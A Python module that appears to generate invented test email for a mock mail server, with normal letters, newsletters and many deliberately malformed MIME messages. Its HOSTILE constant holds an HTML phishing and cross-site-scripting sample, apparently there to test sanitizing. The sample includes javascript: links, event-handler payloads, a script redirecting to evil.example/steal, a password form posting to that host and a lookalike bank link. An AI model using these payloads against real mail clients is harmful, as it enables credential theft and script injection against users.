"""The invented mail: every person, company and address here is made up.

`generate` is deterministic except for the dates, which end at the moment the server started, so
that the inbox always has something from today.
"""
import base64
import email.utils
import quopri
import random
import struct
import zlib

PEOPLE = {
    "es": [("Martín Aguirre", "martin.aguirre@example.com"), ("Sofía Peñalba", "sofi@correo.example.org"),
           ("Joaquín Ledesma", "jledesma@vientosur.example"), ("Abuela Nélida", "nelida@example.net"),
           ("Camila Ríos", "camila.rios@papelera-boreal.example")],
    "en": [("Harper Quill", "harper@acme-labs.example"), ("Owen Marsh", "owen.marsh@example.com"),
           ("Priya Vantor", "priya@northwind-kites.example"), ("Theo Blackwood", "theo@example.org")],
    "pt": [("João Seabra", "joao.seabra@example.com.br"), ("Luíza Antunes", "luiza@maré-azul.example"),
           ("Thiago Brandão", "thiago@example.org")],
}
SUBJECTS = {
    "es": ["Asado del sábado", "Presupuesto de la obra", "Fotos del viaje a la sierra", "Reunión del consorcio",
           "¿Tenés el contrato firmado?", "Turno confirmado", "Cambio de horario", "Receta de la tarta",
           "Mudanza: lista de cajas", "Cumple de Nico"],
    "en": ["Sprint review notes", "Lunch on Thursday?", "Draft of the grant proposal", "Server room keys",
           "Offsite agenda", "Invoice question", "Book club pick", "Flight options", "Quarterly numbers"],
    "pt": ["Reunião de quinta", "Orçamento da reforma", "Fotos da festa", "Confirmação da reserva",
           "Proposta revisada", "Receita da vovó", "Mudança de endereço"],
}
SENTENCES = {
    "es": ["Te paso lo que hablamos ayer.", "Avisame si te sirve el horario.", "Quedó mucho mejor que la primera versión.",
           "Cualquier cosa lo vemos el lunes.", "Mandale un beso a todos.", "El número final todavía no está.",
           "Revisé los papeles y falta una firma.", "Yo llevo la bebida y vos el pan."],
    "en": ["Here is what we discussed yesterday.", "Let me know if the time works for you.",
           "This reads much better than the first version.", "We can sort it out on Monday.",
           "The final figure is still missing.", "I went through the papers and one signature is missing.",
           "Happy to jump on a quick call."],
    "pt": ["Segue o que conversamos ontem.", "Me avisa se o horário funciona.", "Ficou bem melhor que a primeira versão.",
           "Qualquer coisa vemos na segunda.", "O valor final ainda não saiu.", "Um abraço para todo mundo."],
}
HELLO = {"es": "Hola:", "en": "Hi,", "pt": "Oi,"}
BYE = {"es": "Saludos", "en": "Cheers", "pt": "Abraços"}
SHOPS = [("Tienda Faro", "novedades@tienda-faro.example", "es"), ("Kite & Co Weekly", "news@northwind-kites.example", "en"),
         ("Maré Azul Ofertas", "ofertas@mare-azul.example", "pt"), ("Vivero El Ombú", "hola@vivero-ombu.example", "es")]
NOTICES = {
    "social": [("Rondalla", "aviso@rondalla.example", "{who} comentó tu foto"),
               ("Circlet", "no-reply@circlet.example", "{who} wants to connect")],
    "updates": [("Banco Ficticio del Sur", "avisos@banco-ficticio.example", "Tu resumen de cuenta está disponible"),
                ("Parcelo", "tracking@parcelo.example", "Your parcel PX-{n} is on its way"),
                ("Luz y Fuerza Imaginaria", "facturas@lyf.example", "Factura {n} por vencer")],
    "forums": [("Lista vecinal", "vecinos@listas.example.org", "[vecinos] Corte de agua el martes"),
               ("Kernel Gardeners", "gardeners@lists.example", "[gardeners] Re: seed swap #{n}")],
}


def png(width, height, seed):
    rnd = random.Random(seed)
    color = bytes(rnd.randrange(256) for _ in range(3))
    rows = b"".join(
        b"\0" + b"".join(color if (x // 16 + y // 16) % 2 else b"\xf0\xf0\xf0" for x in range(width))
        for y in range(height))

    def chunk(kind, data):
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))

    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(rows)) + chunk(b"IEND", b""))


def pdf(title):
    stream = b"BT /F1 24 Tf 72 720 Td (%s) Tj ET" % title.encode("ascii", "replace").replace(b"(", b"").replace(b")", b"")
    objects = [
        b"<< /Type /Catalog /Pages 2 0 R >>", b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R "
        b"/Resources << /Font << /F1 5 0 R >> >> >>",
        b"<< /Length %d >>\nstream\n%s\nendstream" % (len(stream), stream),
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
    ]
    out, offsets = b"%PDF-1.4\n", []
    for i, body in enumerate(objects, 1):
        offsets.append(len(out))
        out += b"%d 0 obj\n%s\nendobj\n" % (i, body)
    xref = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % (len(objects) + 1)
    out += b"".join(b"%010d 00000 n \n" % o for o in offsets)
    return out + b"trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(objects) + 1, xref)


# --- building messages by hand, so that damaged ones are possible too ---

def word(text):
    """A header value: RFC 2047 when it is not plain ASCII, folded."""
    if text.isascii():
        return text
    chunks, piece = [], ""
    for ch in text:
        if len((piece + ch).encode()) > 42:
            chunks.append(piece)
            piece = ""
        piece += ch
    chunks.append(piece)
    return "\r\n ".join(f"=?UTF-8?B?{base64.b64encode(c.encode()).decode()}?=" for c in chunks)


def address(name, mail):
    if name.isascii():
        return f'"{name}" <{mail}>'
    return f"{word(name)} <{mail}>"


def leaf(mime_type, data, encoding="quoted-printable", extra=()):
    """One MIME entity. `data` is bytes before the transfer encoding."""
    if encoding == "base64":
        body = base64.encodebytes(data).replace(b"\n", b"\r\n")
    elif encoding == "quoted-printable":
        body = quopri.encodestring(data.replace(b"\r\n", b"\n")).replace(b"\n", b"\r\n")
    else:
        body = data
    lines = [f"Content-Type: {mime_type}", f"Content-Transfer-Encoding: {encoding}", *extra]
    return "\r\n".join(lines).encode() + b"\r\n\r\n" + body


def plain(text):
    return leaf('text/plain; charset="UTF-8"', text.replace("\n", "\r\n").encode())


def html(text):
    return leaf('text/html; charset="UTF-8"', text.encode())


def multipart(subtype, boundary, *parts, close=True):
    out = f'Content-Type: multipart/{subtype}; boundary="{boundary}"\r\n\r\n'.encode()
    for part in parts:
        out += b"--" + boundary.encode() + b"\r\n" + part + b"\r\n"
    return out + (b"--" + boundary.encode() + b"--\r\n" if close else b"")


def attachment(mime_type, name, data, disposition="attachment", cid=None):
    if name.isascii():
        kind = f'{mime_type}; name="{name}"'
        where = f'Content-Disposition: {disposition}; filename="{name}"'
    else:  # RFC 2231
        quoted = "".join(c if c.isascii() and (c.isalnum() or c in ".-_") else "".join(
            f"%{b:02X}" for b in c.encode()) for c in name)
        kind = f'{mime_type}; name="{word(name)}"'
        where = f"Content-Disposition: {disposition};\r\n filename*=UTF-8''{quoted}"
    extra = [where] + ([f"Content-ID: <{cid}>"] if cid else [])
    return leaf(kind, data, "base64", extra)


def message(sender, to, subject, date, mid, body, extra=(), raw_subject=None):
    head = [
        f"From: {address(*sender)}", f"To: {address(*to)}",
        f"Subject: {raw_subject if raw_subject is not None else word(subject)}",
        f"Date: {email.utils.formatdate(date)}", f"Message-ID: {mid}", "MIME-Version: 1.0", *extra,
    ]
    return "\r\n".join(head).encode("utf-8", "surrogateescape") + b"\r\n" + body


def fresh(to, sender="Martín Aguirre <martin.aguirre@example.com>", subject=None, body=None, html=None,
          attach=None, inreplyto=None, size=None, number=0):
    """A mail that arrives now (the control command `deliver`)."""
    name, mail = email.utils.parseaddr(sender)
    stamp = email.utils.make_msgid(f"new{number}", "example.com")
    subject = subject or f"Mail nuevo {number}"
    text = body or "Llegó recién.\nUn saludo."
    if size:
        text += "\n" + ("relleno " * 10 + "\n") * (int(size) // 81)
    part = plain(text)
    if html:
        part = multipart("alternative", "alt-new", part, globals()["html"](f"<p>{text}</p>"))
    if attach:
        part = multipart("mixed", "mix-new", part, attachment("application/pdf", "nuevo.pdf", pdf("Nuevo")))
    extra = [f"In-Reply-To: {inreplyto}", f"References: {inreplyto}"] if inreplyto else []
    return message((name, mail), ("", to), subject, None, stamp, part, extra)


HOSTILE = """<html><head><meta http-equiv="refresh" content="0;url=https://evil.example/refresh">
<base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/x.css">
<style>@import url(https://evil.example/i.css); body{background:url(javascript:alert(1))}</style>
<script>document.location='https://evil.example/steal'</script></head>
<body onload="alert(1)"><p onclick="alert(2)">Ganaste un premio</p>
<a href="javascript:alert(3)">Cobrar</a> <a href="JaVaScRiPt:alert(4)">Claim</a>
<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCg1KTwvc2NyaXB0Pg==">Ver</a>
<a href="https://xn--bnco-ficticio.example/login">https://banco-ficticio.example/</a>
<img src=x onerror=alert(6)><svg><script>alert(7)</script></svg>
<form action="https://evil.example/post"><input name="password" type="password"><button>Enviar</button></form>
<iframe src="https://evil.example/frame"></iframe><object data="https://evil.example/o"></object>
<embed src="https://evil.example/e"><scr<script>ipt>alert(8)</script>
<div style="width:9999px">ancho</div></body></html>"""


def specials(me, ago):
    """Hard cases, all recent and in the inbox of the first account."""
    ana = ("Sofía Peñalba", "sofi@correo.example.org")
    out = []

    def add(key, subject, body, sender=ana, raw_subject=None, extra=(), **kw):
        date = ago(len(out) * 1.3 + 0.2)
        raw = message(sender, me, subject, date, f"<special-{key}@example.com>", body, extra, raw_subject)
        out.append(dict(raw=raw, date=date, flags=set(), labels={"\\Inbox"}, category="primary", **kw))

    add("long", "Sobre el expediente " + "de la ampliación de la cocina y el lavadero, con anexos " * 8, plain("Largo."))
    add("emoji", "🎉 ¡Feliz cumple! 🥳🍰 — família 👨‍👩‍👧‍👦 🇦🇷", plain("🎂 Te esperamos 🕗\nBesos 💙"))
    add("latin1", "", leaf("text/plain; charset=ISO-8859-1", "Año nuevo, señor: ¡qué alegría!\r\n".encode("latin-1")),
        raw_subject="=?ISO-8859-1?Q?A=F1o_nuevo:_se=F1al_y_cami=F3n?=")
    add("cp1252", "", leaf("text/plain; charset=windows-1252", "“Comillas” — 20 € …\r\n".encode("cp1252")),
        raw_subject="=?windows-1252?Q?=93Comillas=94_=97_20_=80?=")
    accent = "Información rápida".encode()
    add("split", "", plain("Palabra cortada a la mitad de un carácter."), raw_subject="\r\n ".join(
        f"=?UTF-8?B?{base64.b64encode(c).decode()}?=" for c in (accent[:10], accent[10:])))
    add("koi8", "", leaf("text/plain; charset=KOI8-R", "Привет из списка\r\n".encode("koi8-r"), "base64"),
        raw_subject="=?KOI8-R?B?%s?=" % base64.b64encode("Привет".encode("koi8-r")).decode())
    add("sjis", "", leaf("text/plain; charset=Shift_JIS", "こんにちは\r\n".encode("shift_jis"), "base64"),
        raw_subject="=?Shift_JIS?B?%s?=" % base64.b64encode("こんにちは".encode("shift_jis")).decode())
    add("raw8", "", plain("Asunto en bytes sin codificar."), raw_subject="Asunto crudo: ñandú y canción")
    add("name2231", "Planilla con nombre raro", multipart(
        "mixed", "m2231", plain("Va adjunto."),
        attachment("application/pdf", "presupuesto año “final” ñ.pdf", pdf("Presupuesto"))))
    add("noclose", "Mensaje cortado", multipart("mixed", "nc", plain("Falta el cierre."), close=False))
    add("noboundary", "Multipart sin boundary",
        b"Content-Type: multipart/mixed\r\n\r\nno boundary anywhere\r\n")
    add("badb64", "Base64 roto", b"Content-Type: text/plain; charset=UTF-8\r\n"
        b"Content-Transfer-Encoding: base64\r\n\r\nSG9sYQ!!!%%%\r\n===x")
    add("badqp", "Quoted-printable roto", b"Content-Type: text/plain; charset=nada-99\r\n"
        b"Content-Transfer-Encoding: quoted-printable\r\n\r\n=ZZ =4 =\r\n\xff\xfe=")
    add("badwords", "", b"Content-Type: ;;;=\r\n\r\ncuerpo\r\n", raw_subject="=?UTF-8?B?%%%?= =?x?Z?abc?= =?UTF-8?Q?",
        extra=("References: <<<> nada", "Broken header line without colon"))
    add("headonly", "Solo encabezados", b"")
    deep = plain("En el fondo.")
    for i in range(30):
        deep = multipart("mixed", f"deep{i}", deep)
    add("deep", "Treinta niveles de MIME", deep)
    add("hostile", "Ganaste! Cobrá tu premio", html(HOSTILE), sender=("Premios Ya", "premios@evil.example"))
    add("cid", "Con imagen adentro", multipart(
        "related", "rel1",
        multipart("alternative", "alt1", plain("Mirá el dibujo."), html('<p>Mirá:</p><img src="cid:dibujo@example.com">')),
        attachment("image/png", "dibujo.png", png(160, 120, 1), "inline", "dibujo@example.com")))
    original = message(("Owen Marsh", "owen.marsh@example.com"), me, "Original adentro", ago(90),
                       "<inner@example.com>", plain("Este es el mensaje original."))
    add("rfc822", "Fwd: Original adentro", multipart(
        "mixed", "fw1", plain("Te lo reenvío."),
        b'Content-Type: message/rfc822\r\nContent-Disposition: attachment; filename="original.eml"\r\n\r\n' + original))
    big = "".join(f"Línea {i} del registro completo, con acentos para que pese.\n" for i in range(45000))
    add("big", "Registro completo (3 MB)", multipart(
        "mixed", "big1", plain("Va todo."), attachment("text/plain", "registro.log", big[: 2_250_000].encode())))
    add("bigtext", "Texto enorme", plain(big[:200_000]))
    add("empty", "", plain(""))
    return out


def generate(index, entries, now):
    """The messages of the account number `index`, oldest first."""
    entry = entries[index]
    rnd = random.Random(1000 + index)
    me = (entry.get("name", ""), entry["address"])
    domain = entry["address"].split("@")[1]
    total = entry.get("messages", 50)
    lang_weights = [(6, 2, 2), (1, 8, 1), (4, 2, 4), (4, 4, 2)][index % 4]
    labels = entry.get("labels", [])

    def ago(hours):
        return int(now - hours * 3600)

    mails = specials(me, ago) if index == 0 else []
    mails = mails[:total]
    serial = 0

    def add(sender, to, subject, hours, body, extra=(), seen=None, where=("\\Inbox",), category="primary",
            flags=(), mid=None):
        nonlocal serial
        serial += 1
        mid = mid or f"<m{index}.{serial}@{domain}>"
        date = ago(hours)
        chosen = set(flags)
        if seen if seen is not None else (hours > 30 or rnd.random() < 0.3):
            chosen.add("\\Seen")
        mails.append(dict(raw=message(sender, to, subject, date, mid, body, extra), date=date, flags=chosen,
                          labels=set(where), category=category))
        return mid

    def paragraph(lang):
        return " ".join(rnd.sample(SENTENCES[lang], rnd.randint(2, 4)))

    def letter(lang, who):
        return f"{HELLO[lang]}\n\n{paragraph(lang)}\n\n{paragraph(lang)}\n\n{BYE[lang]},\n{who.split()[0]}\n"

    slot = 0
    while len(mails) < total:
        slot += 1
        # Mostly recent, thinning out towards four months ago.
        hours = 0.5 + rnd.random() ** 2 * 2900
        lang = rnd.choices(("es", "en", "pt"), lang_weights)[0]
        person = rnd.choice(PEOPLE[lang])
        subject = rnd.choice(SUBJECTS[lang])
        where = ["\\Inbox"] if rnd.random() < 0.7 else []
        if labels and rnd.random() < 0.2:
            where.append(rnd.choice(labels))
        if rnd.random() < 0.08:
            where.append("\\Important")
        flags = ["\\Flagged"] if slot % 9 == 8 else []
        kind = slot % 12
        if kind in (0, 1):  # a thread, with my replies in Sent
            refs = []
            previous = ""
            for turn in range(min(rnd.randint(2, 6), total - len(mails))):
                mine = turn % 2 == 1
                sender = me if mine else person
                text = letter(lang, sender[0])
                if previous:
                    text += "\n> " + previous.replace("\n", "\n> ")
                previous = letter(lang, sender[0])
                extra = [f"In-Reply-To: {refs[-1]}", f"References: {' '.join(refs)}"] if refs else []
                refs.append(add(sender, person if mine else me, ("Re: " if turn else "") + subject,
                                max(0.1, hours - turn * 2), plain(text), extra, seen=True if mine else None,
                                where=["\\Sent"] if mine else where, flags=flags))
        elif kind in (2, 3):  # newsletter: remote images, a tracker, one-click unsubscribe
            shop, mail, lang = rnd.choice(SHOPS)
            n = rnd.randrange(1000, 9999)
            title = {"es": "Ofertas de la semana", "en": "This week's picks", "pt": "Ofertas da semana"}[lang]
            cards = "".join(
                f'<tr><td><img src="https://img.example.net/{n}/{i}.png" width="560" height="200" alt="producto {i}">'
                f"<p style='font:16px sans-serif;color:#333'>{paragraph(lang)}</p>"
                f'<a href="https://shop.example.net/p/{n}{i}?utm_source=mail">{title} &rarr;</a></td></tr>'
                for i in range(rnd.randint(2, 6)))
            page = (
                f'<!DOCTYPE html><html><head><meta charset="utf-8"><style>td{{padding:8px}}</style></head><body>'
                f'<div style="display:none">{title}&nbsp;&zwnj;&nbsp;&zwnj;&nbsp;&zwnj;</div>'
                f'<table width="600" align="center" bgcolor="#ffffff">{cards}</table>'
                f'<img src="https://track.example.net/o.gif?id={n}" width="1" height="1" alt=""></body></html>')
            add((shop, mail), me, f"{title} #{n} 🛍️", hours,
                multipart("alternative", f"nl{serial}", plain(f"{title}\nhttps://shop.example.net/{n}"), html(page)),
                [f"List-Unsubscribe: <https://shop.example.net/u/{n}>, <mailto:baja@{mail.split('@')[1]}>",
                 "List-Unsubscribe-Post: List-Unsubscribe=One-Click"], category="promotions")
        elif kind in (4, 5, 6):
            category = ("social", "updates", "forums")[kind - 4]
            name, mail, title = rnd.choice(NOTICES[category])
            title = title.format(who=person[0], n=rnd.randrange(1000, 9999))
            text = paragraph(lang)
            add((name, mail), me, title, hours,
                multipart("alternative", f"no{serial}", plain(text), html(f"<p>{text}</p>")) if kind == 5 else plain(text),
                category=category)
        elif kind == 7:  # attachments
            files = [attachment("application/pdf", f"documento-{serial}.pdf", pdf(subject))]
            if rnd.random() < 0.6:
                files.append(attachment("image/png", f"foto-{serial}.png", png(320, 240, serial)))
            add(person, me, subject, hours, multipart("mixed", f"mx{serial}", plain(letter(lang, person[0])), *files),
                where=where, flags=flags)
        elif kind == 8:  # plain and HTML
            text = letter(lang, person[0])
            add(person, me, subject, hours, multipart(
                "alternative", f"al{serial}", plain(text),
                html("<div>" + text.replace("\n", "<br>") + "</div>")), where=where, flags=flags)
        elif kind == 9 and slot % 24 == 9:
            add(("Sorteo Total", "sorteo@spam.example"), me, "Usted ha sido seleccionado", hours,
                html(HOSTILE), where=["\\Spam"])
        elif kind == 9:
            add(person, me, subject, hours, plain(letter(lang, person[0])), where=["\\Trash"])
        elif kind == 10 and slot % 36 == 10:
            add(me, person, subject, hours, plain("Borrador: " + paragraph(lang)), where=["\\Draft"],
                flags=["\\Draft"], seen=True)
        elif kind == 10:  # sent by me
            add(me, person, subject, hours, plain(letter(lang, me[0])), where=["\\Sent"], seen=True)
        else:
            add(person, me, subject, hours, plain(letter(lang, person[0])), where=where, flags=flags)
    return sorted(mails, key=lambda m: m["date"])
